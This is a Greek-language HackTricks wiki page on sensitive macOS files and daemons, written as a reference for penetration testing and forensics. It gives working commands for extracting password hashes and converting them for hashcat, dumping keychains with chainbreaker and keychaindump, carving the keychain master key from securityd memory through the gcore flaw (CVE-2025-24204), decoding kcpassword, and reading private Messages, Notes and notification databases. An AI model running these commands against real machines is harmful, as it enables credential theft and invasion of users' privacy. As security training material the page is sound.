# <span class="translation-source-anchor" id="macos-sensitive-locations--interesting-daemons"></span>Ευαίσθητες τοποθεσίες και ενδιαφέροντες δαίμονες του macOS

{{#include ../../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="passwords"></span>Κωδικοί πρόσβασης

### <span class="translation-source-anchor" id="shadow-passwords"></span>Κωδικοί πρόσβασης Shadow

Ο κωδικός πρόσβασης Shadow αποθηκεύεται μαζί με τις ρυθμίσεις του χρήστη σε αρχεία plist που βρίσκονται στο **`/var/db/dslocal/nodes/Default/users/`**.\
Η παρακάτω εντολή μίας γραμμής μπορεί να χρησιμοποιηθεί για την εξαγωγή **όλων των πληροφοριών για τους χρήστες** (συμπεριλαμβανομένων των πληροφοριών κατακερματισμού):

```bash
for l in /var/db/dslocal/nodes/Default/users/*; do if [ -r "$l" ];then echo "$l"; defaults read "$l"; fi; done
```

[**Σενάρια όπως αυτό**](https://gist.github.com/teddziuba/3ff08bdda120d1f7822f3baf52e606c2) ή [**αυτό**](https://github.com/octomagon/davegrohl.git) μπορούν να χρησιμοποιηθούν για τη μετατροπή του κατακερματισμού στη **μορφή** του **hashcat**.

Μια εναλλακτική εντολή μίας γραμμής που εξάγει τα διαπιστευτήρια όλων των μη υπηρεσιακών λογαριασμών σε μορφή hashcat `-m 7100` (macOS PBKDF2-SHA512):

```bash
sudo bash -c 'for i in $(find /var/db/dslocal/nodes/Default/users -type f -regex "[^_]*"); do plutil -extract name.0 raw $i | awk "{printf \$0\":\$ml\$\"}"; for j in {iterations,salt,entropy}; do l=$(k=$(plutil -extract ShadowHashData.0 raw $i) && base64 -d <<< $k | plutil -extract SALTED-SHA512-PBKDF2.$j raw -); if [[ $j == iterations ]]; then echo -n $l; else base64 -d <<< $l | xxd -p -c 0 | awk "{printf \"$\"\$0}"; fi; done; echo ""; done'
```

Ένας άλλος τρόπος για να αποκτήσετε το `ShadowHashData` ενός χρήστη είναι μέσω του `dscl`: `` sudo dscl . -read /Users/`whoami` ShadowHashData ``

#### <span class="translation-source-anchor" id="convert-copied-shadowhashdata-on-linux"></span>Μετατροπή αντιγραμμένου ShadowHashData στο Linux

Αν το χαρακτηριστικό αντιγράφηκε σε έναν υπολογιστή Linux για την αναζήτηση κωδικών, αποθηκεύστε **μόνο τα δεκαεξαδικά byte του** (όχι την ετικέτα `ShadowHashData:`) στο `shadowhash.hex`. Στο Ubuntu, το `libplist-utils` μετατρέπει το αποκωδικοποιημένο δυαδικό plist σε αναγνώσιμο XML χωρίς το `plutil` του macOS.<sup>[[5]](#references)</sup>

```bash
sudo apt install libplist-utils
xxd -r -p shadowhash.hex > shadowhash.bplist
plistutil -i shadowhash.bplist -o shadowhash.xml -f xml1
```

Στο XML, χρησιμοποιήστε τα `iterations` και τις τιμές base64 των `salt` και `entropy` από το **`SALTED-SHA512-PBKDF2`**, όχι τον ξεχωριστό επαληθευτή SRP. Ορίστε τα `salt_b64` και `entropy_b64` στο αντίστοιχο περιεχόμενό τους στο XML `<data>`. Αποκωδικοποιήστε τα σε δεκαεξαδική μορφή και σχηματίστε μία γραμμή ως `$ml$<iterations>$<salt_hex>$<entropy_hex>` για τη λειτουργία `7100` του Hashcat. Πρόκειται για δοκιμή εικασιών εκτός σύνδεσης μετά την απόκτηση κατακερματισμού με προνόμια, όχι για μέθοδο αρχικής πρόσβασης ή κλιμάκωσης προνομίων.<sup>[[5]](#references)[[6]](#references)</sup>

```bash
printf '%s' "$salt_b64" | base64 -d | xxd -p -c 2000
printf '%s' "$entropy_b64" | base64 -d | xxd -p -c 2000
```

### /etc/master.passwd

Αυτό το αρχείο **χρησιμοποιείται μόνο** όταν το αναγνωριστικό συστήματος εκτελείται σε **λειτουργία ενός χρήστη** (οπότε όχι πολύ συχνά).

### <span class="translation-source-anchor" id="keychain-dump"></span>Εξαγωγή Keychain

Σημειώστε ότι κατά τη χρήση του δυαδικού αρχείου security για την **εξαγωγή των αποκρυπτογραφημένων κωδικών πρόσβασης**, θα εμφανιστούν αρκετές προτροπές που ζητούν από τον χρήστη να επιτρέψει αυτήν τη λειτουργία.

```bash
#security
security dump-trust-settings [-s] [-d] #List certificates
security list-keychains #List keychain dbs
security list-smartcards #List smartcards
security dump-keychain | grep -A 5 "keychain" | grep -v "version" #List keychains entries
security dump-keychain -d #Dump all the info, included secrets (the user will be asked for his password, even if root)
```

Στα σύγχρονα macOS, τα πιο ενδιαφέροντα αποθετήρια δεδομένων είναι συνήθως τα **`~/Library/Keychains/login.keychain-db`** και **`/Library/Keychains/System.keychain`**. Πρόκειται για αρχεία που βασίζονται σε SQLite, αλλά η πρόσβαση σε απλό κείμενο εξακολουθεί να μεσολαβείται από το **`securityd`**: η κλοπή της ακατέργαστης βάσης δεδομένων παρέχει κυρίως μεταδεδομένα και κρυπτογραφημένα τμήματα δεδομένων, εκτός αν ανακτήσετε επίσης τον κωδικό πρόσβασης του χρήστη, το `SystemKey` ή ένα κύριο κλειδί από τη μνήμη.<sup>[[2]](#references)</sup>

### [Keychaindump](https://github.com/juuso/keychaindump)

> [!CAUTION]
> Με βάση αυτό το σχόλιο [juuso/keychaindump#10 (σχόλιο)](https://github.com/juuso/keychaindump/issues/10#issuecomment-751218760), φαίνεται ότι αυτά τα εργαλεία δεν λειτουργούν πλέον στο Big Sur.

### <span class="translation-source-anchor" id="keychaindump-overview"></span>Επισκόπηση του Keychaindump

Έχει αναπτυχθεί ένα εργαλείο με την ονομασία **keychaindump** για την εξαγωγή κωδικών πρόσβασης από τα keychain του macOS, αλλά έχει περιορισμούς σε νεότερες εκδόσεις του macOS, όπως το Big Sur, όπως αναφέρεται σε μια [συζήτηση](https://github.com/juuso/keychaindump/issues/10#issuecomment-751218760). Η χρήση του **keychaindump** απαιτεί από τον εισβολέα να αποκτήσει πρόσβαση και να κλιμακώσει τα προνόμιά του σε επίπεδο **root**. Το εργαλείο αξιοποιεί το γεγονός ότι, για λόγους ευκολίας, η κλειδοθήκη ξεκλειδώνεται από προεπιλογή κατά τη σύνδεση του χρήστη, επιτρέποντας στις εφαρμογές να έχουν πρόσβαση σε αυτήν χωρίς να απαιτείται επανειλημμένα ο κωδικός πρόσβασης του χρήστη. Ωστόσο, αν ο χρήστης επιλέξει να κλειδώνει την κλειδοθήκη του μετά από κάθε χρήση, το **keychaindump** καθίσταται αναποτελεσματικό.

Το **Keychaindump** λειτουργεί στοχεύοντας μια συγκεκριμένη διεργασία που ονομάζεται **securityd**, την οποία η Apple περιγράφει ως δαίμονα για λειτουργίες εξουσιοδότησης και κρυπτογράφησης, απαραίτητο για την πρόσβαση στην κλειδοθήκη. Η διαδικασία εξαγωγής περιλαμβάνει τον εντοπισμό ενός **Κύριου κλειδιού** που προκύπτει από τον κωδικό πρόσβασης σύνδεσης του χρήστη. Αυτό το κλειδί είναι απαραίτητο για την ανάγνωση του αρχείου της κλειδοθήκης. Για να εντοπίσει το **Κύριο κλειδί**, το **keychaindump** σαρώνει τη σωρό μνήμης του **securityd** χρησιμοποιώντας την εντολή `vmmap`, αναζητώντας πιθανά κλειδιά σε περιοχές με την ένδειξη `MALLOC_TINY`. Η ακόλουθη εντολή χρησιμοποιείται για την εξέταση αυτών των θέσεων μνήμης:

```bash
sudo vmmap <securityd PID> | grep MALLOC_TINY
```

Αφού εντοπίσει πιθανά κύρια κλειδιά, το **keychaindump** αναζητά στις σωρούς ένα συγκεκριμένο μοτίβο (`0x0000000000000018`) που υποδεικνύει έναν υποψήφιο για κύριο κλειδί. Για να χρησιμοποιηθεί αυτό το κλειδί απαιτούνται επιπλέον βήματα, μεταξύ των οποίων η αποκωδικοποίηση της απόκρυψης, όπως περιγράφεται στον πηγαίο κώδικα του **keychaindump**. Οι αναλυτές που ασχολούνται με αυτό το πεδίο θα πρέπει να σημειώσουν ότι τα κρίσιμα δεδομένα για την αποκρυπτογράφηση της κλειδοθήκης αποθηκεύονται στη μνήμη της διεργασίας **securityd** . Παράδειγμα εντολής εκτέλεσης του **keychaindump** :

```bash
sudo ./keychaindump
```

### chainbreaker

Το [**Chainbreaker**](https://github.com/n0fate/chainbreaker) μπορεί να εξαγάγει τους ακόλουθους τύπους πληροφοριών από μια κλειδοθήκη macOS με εγκληματολογικά ορθό τρόπο:

- Κατακερματισμένος κωδικός πρόσβασης κλειδοθήκης, κατάλληλος για αποκρυπτογράφηση με το [hashcat](https://hashcat.net/hashcat/) ή το [John the Ripper](https://www.openwall.com/john/)
- Κωδικοί πρόσβασης στο Διαδίκτυο
- Γενικοί κωδικοί πρόσβασης
- Ιδιωτικά κλειδιά
- Δημόσια κλειδιά
- Πιστοποιητικά X509
- Ασφαλείς σημειώσεις
- Κωδικοί πρόσβασης Appleshare

Με δεδομένο τον κωδικό πρόσβασης ξεκλειδώματος της κλειδοθήκης, ένα κύριο κλειδί που αποκτήθηκε με το [volafox](https://github.com/n0fate/volafox) ή το [volatility](https://github.com/volatilityfoundation/volatility), ή ένα αρχείο ξεκλειδώματος όπως το SystemKey, το Chainbreaker θα παρέχει επίσης κωδικούς πρόσβασης σε απλό κείμενο.

Χωρίς κάποια από αυτές τις μεθόδους ξεκλειδώματος της κλειδοθήκης, το Chainbreaker θα εμφανίσει όλες τις υπόλοιπες διαθέσιμες πληροφορίες.

#### <span class="translation-source-anchor" id="dump-keychain-keys"></span>**Εξαγωγή κλειδιών κλειδοθήκης**

```bash
#Dump all keys of the keychain (without the passwords)
python2.7 chainbreaker.py --dump-all /Library/Keychains/System.keychain
```

#### <span class="translation-source-anchor" id="dump-keychain-keys-with-passwords-with-systemkey"></span>**Εξαγωγή κλειδιών κλειδοθήκης (με κωδικούς πρόσβασης) με το SystemKey**

```bash
# First, get the keychain decryption key
# To get this decryption key you need to be root and SIP must be disabled
hexdump -s 8 -n 24 -e '1/1 "%.2x"' /var/db/SystemKey && echo
## Use the previous key to decrypt the passwords
python2.7 chainbreaker.py --dump-all --key 0293847570022761234562947e0bcd5bc04d196ad2345697 /Library/Keychains/System.keychain
```

#### <span class="translation-source-anchor" id="dump-keychain-keys-with-passwords-cracking-the-hash"></span>**Εξαγωγή κλειδιών κλειδοθήκης (με κωδικούς πρόσβασης) με παραβίαση του κατακερματισμού**

```bash
# Get the keychain hash
python2.7 chainbreaker.py --dump-keychain-password-hash /Library/Keychains/System.keychain
# Crack it with hashcat
hashcat.exe -m 23100 --keep-guessing hashes.txt dictionary.txt
# Use the key to decrypt the passwords
python2.7 chainbreaker.py --dump-all --key 0293847570022761234562947e0bcd5bc04d196ad2345697 /Library/Keychains/System.keychain
```

#### <span class="translation-source-anchor" id="dump-keychain-keys-with-passwords-with-memory-dump"></span>**Εξαγωγή κλειδιών Keychain (με κωδικούς πρόσβασης) μέσω αποτύπωσης μνήμης**

[Ακολουθήστε αυτά τα βήματα](../index.html#dumping-memory-with-osxpmem) για να πραγματοποιήσετε **αποτύπωση μνήμης**

```bash
#Use volafox (https://github.com/n0fate/volafox) to extract possible keychain passwords
# Unfortunately, Volafox does not support recent macOS versions
python vol.py -i ~/Desktop/show/macosxml.mem -o keychaindump

#Try to extract the passwords using the extracted keychain passwords
python2.7 chainbreaker.py --dump-all --key 0293847570022761234562947e0bcd5bc04d196ad2345697 /Library/Keychains/System.keychain
```

#### <span class="translation-source-anchor" id="dump-keychain-keys-with-passwords-using-users-password"></span>**Εξαγωγή κλειδιών Keychain (με κωδικούς πρόσβασης) με τον κωδικό πρόσβασης του χρήστη**

Αν γνωρίζετε τον κωδικό πρόσβασης του χρήστη, μπορείτε να τον χρησιμοποιήσετε για να **εξαγάγετε και να αποκρυπτογραφήσετε τα Keychain που ανήκουν στον χρήστη**.

```bash
#Prompt to ask for the password
python2.7 chainbreaker.py --dump-all --password-prompt /Users/<username>/Library/Keychains/login.keychain-db
```

### <span class="translation-source-anchor" id="keychain-master-key-via-gcore-entitlement-cve-2025-24204"></span>Κύριο κλειδί Keychain μέσω του δικαιώματος `gcore` (CVE-2025-24204)

Το macOS 15.0 (Sequoia) περιλάμβανε το `/usr/bin/gcore` με το δικαίωμα **`com.apple.system-task-ports.read`** , επομένως οποιοσδήποτε τοπικός διαχειριστής (ή κακόβουλη υπογεγραμμένη εφαρμογή) μπορούσε να αποτυπώσει τη μνήμη **οποιασδήποτε διεργασίας, ακόμη και με ενεργοποιημένα τα SIP/TCC**. Η αποτύπωση του `securityd` αποκαλύπτει **το κύριο κλειδί Keychain** σε μορφή απλού κειμένου και επιτρέπει την αποκρυπτογράφηση του `login.keychain-db` χωρίς τον κωδικό πρόσβασης του χρήστη.<sup>[[1]](#references)</sup>

**Γρήγορη αναπαραγωγή σε ευάλωτες εκδόσεις (15.0–15.2):**

```bash
sudo pgrep securityd        # usually a single PID
sudo gcore -o /tmp/securityd $(pgrep securityd)   # produces /tmp/securityd.<pid>
python3 - <<'PY'
import mmap,re,sys
with open('/tmp/securityd.'+sys.argv[1],'rb') as f:
    mm=mmap.mmap(f.fileno(),0,access=mmap.ACCESS_READ)
    for m in re.finditer(b'\x00\x00\x00\x00\x00\x00\x00\x18.{96}',mm):
        c=m.group(0)
        if b'SALTED-SHA512-PBKDF2' in c: print(c.hex()); break
PY $(pgrep securityd)
```
Δώστε το εξαχθέν κλειδί σε δεκαεξαδική μορφή στο Chainbreaker (`--key <hex>`) για να αποκρυπτογραφήσετε το login keychain. Η Apple αφαίρεσε το δικαίωμα στο **macOS 15.3+**, επομένως αυτό λειτουργεί μόνο σε μη ενημερωμένες εκδόσεις του Sequoia ή σε συστήματα που διατήρησαν το ευάλωτο δυαδικό αρχείο.

### kcpassword

Το αρχείο **kcpassword** περιέχει τον **κωδικό πρόσβασης σύνδεσης του χρήστη**, αλλά μόνο αν ο κάτοχος του συστήματος έχει **ενεργοποιήσει την αυτόματη σύνδεση**. Έτσι, ο χρήστης συνδέεται αυτόματα χωρίς να του ζητηθεί κωδικός πρόσβασης (κάτι που δεν είναι ιδιαίτερα ασφαλές).

Ο κωδικός πρόσβασης είναι αποθηκευμένος στο αρχείο **`/etc/kcpassword`** σε μορφή XOR με το κλειδί **`0x7D 0x89 0x52 0x23 0xD2 0xBC 0xDD 0xEA 0xA3 0xB9 0x1F`**. Αν ο κωδικός πρόσβασης του χρήστη είναι μεγαλύτερος από το κλειδί, το κλειδί θα χρησιμοποιηθεί ξανά.\
Έτσι, η ανάκτηση του κωδικού πρόσβασης είναι αρκετά εύκολη, για παράδειγμα με χρήση σεναρίων όπως [**αυτό**](https://gist.github.com/opshope/32f65875d45215c3677d).

## <span class="translation-source-anchor" id="interesting-information-in-databases"></span>Ενδιαφέρουσες πληροφορίες σε βάσεις δεδομένων

### <span class="translation-source-anchor" id="messages"></span>Μηνύματα

```bash
sqlite3 $HOME/Library/Messages/chat.db .tables
sqlite3 $HOME/Library/Messages/chat.db 'select * from message'
sqlite3 $HOME/Library/Messages/chat.db 'select * from attachment'
sqlite3 $HOME/Library/Messages/chat.db 'select * from deleted_messages'
sqlite3 $HOME/Suggestions/snippets.db 'select * from emailSnippets'
```

### <span class="translation-source-anchor" id="notifications"></span>Ειδοποιήσεις

Πριν από το **Sequoia**, συνήθως μπορείτε να βρείτε τη βάση δεδομένων του Κέντρου ειδοποιήσεων στο **`$(getconf DARWIN_USER_DIR)/com.apple.notificationcenter/db2/db`**. Στο **Sequoia+** , η Apple τη μετέφερε στο προστατευμένο από το TCC κοντέινερ ομάδας **`$HOME/Library/Group Containers/group.com.apple.usernoted/db2/db`**.

Οι περισσότερες ενδιαφέρουσες πληροφορίες αποθηκεύονται σε στήλες **blob** , επομένως θα χρειαστεί να εξαγάγετε αυτό το περιεχόμενο και να το μετατρέψετε σε μορφή αναγνώσιμη από άνθρωπο (`plutil -p -`, `strings` ή έναν μικρό αναλυτή). Παραδείγματα γρήγορης διαλογής:

```bash
# Legacy location (older releases / affected builds)
DA=$(getconf DARWIN_USER_DIR)
strings "$DA/com.apple.notificationcenter/db2/db" | grep -i -A4 slack
sqlite3 "$DA/com.apple.notificationcenter/db2/db"   "select hex(data) from record order by delivered_date desc limit 1;" | xxd -r -p - | plutil -p -

# Sequoia+ location (TCC-protected)
sqlite3 "$HOME/Library/Group Containers/group.com.apple.usernoted/db2/db"   "select app_identifier, presented, datetime(delivered_date+978307200,'unixepoch'), hex(data) from record order by delivered_date desc limit 5;"
```

#### <span class="translation-source-anchor" id="recent-privacy-issues-notificationcenter-db"></span>Πρόσφατα ζητήματα απορρήτου (βάση δεδομένων NotificationCenter)

- Στα macOS **14.7–15.1** , η Apple αποθήκευε το περιεχόμενο των banner στη βάση δεδομένων SQLite `db2/db` χωρίς κατάλληλη απόκρυψη ευαίσθητων δεδομένων. Τα CVE **CVE-2024-44292/44293/40838/54504** επέτρεπαν σε οποιονδήποτε τοπικό χρήστη να διαβάσει το κείμενο ειδοποιήσεων άλλων χρηστών απλώς ανοίγοντας τη βάση δεδομένων (χωρίς προτροπή TCC).<sup>[[3]](#references)</sup>
- Η Apple αντιμετώπισε το πρόβλημα μεταφέροντας τη βάση δεδομένων στο `group.com.apple.usernoted` και προστατεύοντάς την με το TCC σε νεότερες εκδόσεις του Sequoia. Έτσι, στα τρέχοντα συστήματα συνήθως χρειάζεστε το κατάλληλο περιβάλλον χρήστη ή παράκαμψη του TCC για να την διαβάσετε.<sup>[[4]](#references)</sup>
- Σε παλαιότερα τερματικά, αντιγράψτε μαζί τα αρχεία `db`, `db-wal` και `db-shm` πριν από την ενημέρωση ή την επανεκκίνηση, αν θέλετε να διατηρήσετε τα τεχνικά ευρήματα.

### <span class="translation-source-anchor" id="notes"></span>Σημειώσεις

Οι **σημειώσεις** των χρηστών βρίσκονται στο `~/Library/Group Containers/group.com.apple.notes/NoteStore.sqlite`

```bash
sqlite3 ~/Library/Group\ Containers/group.com.apple.notes/NoteStore.sqlite .tables

# ZICNOTEDATA.ZDATA is usually a gzip-compressed protobuf blob
for i in $(sqlite3 ~/Library/Group\ Containers/group.com.apple.notes/NoteStore.sqlite "select Z_PK from ZICNOTEDATA;"); do sqlite3 ~/Library/Group\ Containers/group.com.apple.notes/NoteStore.sqlite "select writefile('body1.gz.z', ZDATA) from ZICNOTEDATA where Z_PK = '$i';"; zcat body1.gz.z ; done
```

Αν η παραπάνω μονογραμμική εντολή παράγει υπερβολικά πολύ θόρυβο, εξαγάγετε το `ZICNOTEDATA.ZDATA`, αποσυμπιέστε το με gunzip και αναλύστε το protobuf: αυτό είναι συνήθως πιο αξιόπιστο από την απευθείας εκτέλεση του `strings` στο SQLite.

### <span class="translation-source-anchor" id="background-tasks--login-items"></span>Εργασίες παρασκηνίου / Στοιχεία σύνδεσης

Από το **Ventura**, τα στοιχεία σύνδεσης που έχουν εγκριθεί από τον χρήστη και αρκετές εργασίες παρασκηνίου καταγράφονται σε αποθήκες **BTM** , όπως η **`~/Library/Application Support/com.apple.backgroundtaskmanagementagent/backgrounditems.btm`** και η έκδοση της κρυφής μνήμης συστήματος **`/private/var/db/com.apple.backgroundtaskmanagement/BackgroundItems-v<xx>.btm`**.

Αυτά τα αρχεία είναι χρήσιμα για τον γρήγορο εντοπισμό μηχανισμών persistence, βοηθητικών εργαλείων και ορισμένων στοιχείων παρασκηνίου που διαχειρίζονται μέσω MDM:

```bash
plutil -p ~/Library/Application\ Support/com.apple.backgroundtaskmanagementagent/backgrounditems.btm | head -100
sfltool dumpbtm
```

Για πληροφορίες σχετικά με το persistence και τα εσωτερικά του BTM, δείτε τη [σελίδα των τοποθεσιών αυτόματης εκκίνησης](../../macos-auto-start-locations.md#login-items) και τις [σημειώσεις για τη διαχείριση εργασιών παρασκηνίου](../macos-security-protections/README.md#background-tasks-management).

## <span class="translation-source-anchor" id="preferences"></span>Προτιμήσεις

Στις εφαρμογές macOS, οι προτιμήσεις βρίσκονται στο **`$HOME/Library/Preferences`** , ενώ στο iOS βρίσκονται στο `/var/mobile/Containers/Data/Application/<UUID>/Library/Preferences`.

Στο macOS, το εργαλείο γραμμής εντολών **`defaults`** μπορεί να χρησιμοποιηθεί για την **τροποποίηση του αρχείου προτιμήσεων**.

Το **`/usr/sbin/cfprefsd`** παρέχει τις υπηρεσίες XPC `com.apple.cfprefsd.daemon` και `com.apple.cfprefsd.agent` και μπορεί να κληθεί για την εκτέλεση ενεργειών, όπως η τροποποίηση προτιμήσεων.

## <span class="translation-source-anchor" id="opendirectory-permissionsplist"></span>Δικαιώματα OpenDirectory.plist

Το αρχείο `/System/Library/OpenDirectory/permissions.plist` περιέχει δικαιώματα που εφαρμόζονται στα χαρακτηριστικά κόμβων και προστατεύεται από το SIP.\
Αυτό το αρχείο εκχωρεί δικαιώματα σε συγκεκριμένους χρήστες βάσει UUID (και όχι uid), ώστε να μπορούν να έχουν πρόσβαση σε συγκεκριμένες ευαίσθητες πληροφορίες, όπως τα `ShadowHashData`, `HeimdalSRPKey` και `KerberosKeys`, μεταξύ άλλων:

```xml
[...]
<key>dsRecTypeStandard:Computers</key>
<dict>
	<key>dsAttrTypeNative:ShadowHashData</key>
	<array>
		<dict>
			<!-- allow wheel even though it's implicit -->
			<key>uuid</key>
			<string>ABCDEFAB-CDEF-ABCD-EFAB-CDEF00000000</string>
			<key>permissions</key>
			<array>
				<string>readattr</string>
				<string>writeattr</string>
			</array>
		</dict>
	</array>
	<key>dsAttrTypeNative:KerberosKeys</key>
	<array>
		<dict>
			<!-- allow wheel even though it's implicit -->
			<key>uuid</key>
			<string>ABCDEFAB-CDEF-ABCD-EFAB-CDEF00000000</string>
			<key>permissions</key>
			<array>
				<string>readattr</string>
				<string>writeattr</string>
			</array>
		</dict>
	</array>
[...]
```

## <span class="translation-source-anchor" id="system-notifications"></span>Ειδοποιήσεις συστήματος

### <span class="translation-source-anchor" id="darwin-notifications"></span>Ειδοποιήσεις Darwin

Ο κύριος δαίμονας για τις ειδοποιήσεις είναι το **`/usr/sbin/notifyd`**. Για να λαμβάνουν ειδοποιήσεις, οι πελάτες πρέπει να εγγραφούν μέσω της θύρας Mach `com.apple.system.notification_center` (ελέγξτε τις με το `sudo lsmp -p <pid notifyd>`). Ο δαίμονας ρυθμίζεται μέσω του αρχείου `/etc/notify.conf`.

Τα ονόματα που χρησιμοποιούνται για τις ειδοποιήσεις είναι μοναδικές σημειογραφίες αντίστροφου DNS και, όταν αποστέλλεται μια ειδοποίηση σε κάποιο από αυτά, τη λαμβάνουν οι πελάτες που έχουν δηλώσει ότι μπορούν να τη διαχειριστούν.

Μπορείτε να αποθηκεύσετε την τρέχουσα κατάσταση (και να δείτε όλα τα ονόματα) στέλνοντας το σήμα SIGUSR2 στη διεργασία notifyd και διαβάζοντας το αρχείο που δημιουργείται: `/var/run/notifyd_<pid>.status`:

```bash
ps -ef | grep -i notifyd
    0   376     1   0 15Mar24 ??        27:40.97 /usr/sbin/notifyd

sudo kill -USR2 376

cat /var/run/notifyd_376.status
[...]
pid: 94379   memory 5   plain 0   port 0   file 0   signal 0   event 0   common 10
  memory: com.apple.system.timezone
  common: com.apple.analyticsd.running
  common: com.apple.CFPreferences._domainsChangedExternally
  common: com.apple.security.octagon.joined-with-bottle
[...]
```

### <span class="translation-source-anchor" id="distributed-notification-center"></span>Κατανεμημένο Κέντρο ειδοποιήσεων

Το **Κατανεμημένο Κέντρο ειδοποιήσεων** , του οποίου το κύριο εκτελέσιμο είναι το **`/usr/sbin/distnoted`**, είναι ένας ακόμη τρόπος αποστολής ειδοποιήσεων. Παρέχει ορισμένες υπηρεσίες XPC και εκτελεί ορισμένους ελέγχους για να προσπαθήσει να επαληθεύσει τους πελάτες.

### <span class="translation-source-anchor" id="apple-push-notifications-apn"></span>Ειδοποιήσεις Apple Push (APN)

Σε αυτή την περίπτωση, οι εφαρμογές μπορούν να εγγραφούν σε **θέματα**. Ο πελάτης δημιουργεί ένα διακριτικό επικοινωνώντας με τους διακομιστές της Apple μέσω του **`apsd`**.\
Στη συνέχεια, οι πάροχοι θα έχουν επίσης δημιουργήσει ένα διακριτικό και θα μπορούν να συνδεθούν με τους διακομιστές της Apple για να στέλνουν μηνύματα στους πελάτες. Αυτά τα μηνύματα θα λαμβάνονται τοπικά από το **`apsd`** , το οποίο θα προωθεί την ειδοποίηση στην εφαρμογή που την αναμένει.

Οι προτιμήσεις βρίσκονται στο `/Library/Preferences/com.apple.apsd.plist`.

Υπάρχει μια τοπική βάση δεδομένων μηνυμάτων στο macOS, στη θέση `/Library/Application\ Support/ApplePushService/aps.db`, και στο iOS, στη θέση `/var/mobile/Library/ApplePushService`. Περιλαμβάνει 3 πίνακες: `incoming_messages`, `outgoing_messages` και `channel`.

```bash
sudo sqlite3 /Library/Application\ Support/ApplePushService/aps.db
```

Είναι επίσης δυνατό να λάβετε πληροφορίες σχετικά με την υπηρεσία παρασκηνίου και τις συνδέσεις χρησιμοποιώντας:

```bash
/System/Library/PrivateFrameworks/ApplePushService.framework/apsctl status
```

## <span class="translation-source-anchor" id="user-notifications"></span>Ειδοποιήσεις χρήστη

Πρόκειται για ειδοποιήσεις που ο χρήστης θα πρέπει να βλέπει στην οθόνη:

- **`CFUserNotification`**: Αυτά τα API παρέχουν έναν τρόπο εμφάνισης ενός αναδυόμενου παραθύρου με ένα μήνυμα στην οθόνη.
- **Ο πίνακας ανακοινώσεων**: Εμφανίζει στο iOS ένα πανό που εξαφανίζεται και αποθηκεύεται στο Κέντρο γνωστοποιήσεων.
- **`NSUserNotificationCenter`**: Η παλαιότερη υπηρεσία του κέντρου γνωστοποιήσεων στο macOS. Σε παλαιότερες εκδόσεις, η βάση δεδομένων συνήθως βρίσκεται στη θέση `/var/folders/<user temp>/0/com.apple.notificationcenter/db2/db`· στο Sequoia και σε νεότερες εκδόσεις, μεταφέρθηκε στη θέση `~/Library/Group Containers/group.com.apple.usernoted/db2/db`.

## <span class="translation-source-anchor" id="references"></span>Πηγές

- [1] [HelpNetSecurity – Το δικαίωμα gcore του macOS επέτρεπε την εξαγωγή του κύριου κλειδιού της Κλειδοθήκης (CVE-2025-24204)](https://www.helpnetsecurity.com/2025/09/04/macos-gcore-vulnerability-cve-2025-24204/)
- [2] [Ασφάλεια πλατφορμών Apple – Προστασία δεδομένων Κλειδοθήκης](https://support.apple.com/guide/security/keychain-data-protection-secb0694df1a/web)
- [3] [Rapid7 – Αποκάλυψη δεδομένων SQLite του Κέντρου γνωστοποιήσεων (CVE-2024-44292 κ.ά.)](https://www.rapid7.com/db/vulnerabilities/apple-osx-notificationcenter-cve-2024-44292/)
- [4] [9to5Mac – Η Apple αντιμετωπίζει τις ανησυχίες για το απόρρητο σχετικά με τη βάση δεδομένων του Κέντρου γνωστοποιήσεων στο macOS Sequoia](https://9to5mac.com/2024/09/01/security-bite-apple-addresses-privacy-concerns-around-notification-center-database-in-macos-sequoia/)
- [5] [SRA Labs – Παραβίαση κωδικών πρόσβασης macOS](https://labs.sra.io/posts/macospasswordcracking)
- [6] [Παραδείγματα κατακερματισμών Hashcat – macOS v10.8+ (PBKDF2-SHA512)](https://hashcat.net/wiki/doku.php?id=example_hashes)

{{#include ../../../banners/hacktricks-training.md}}
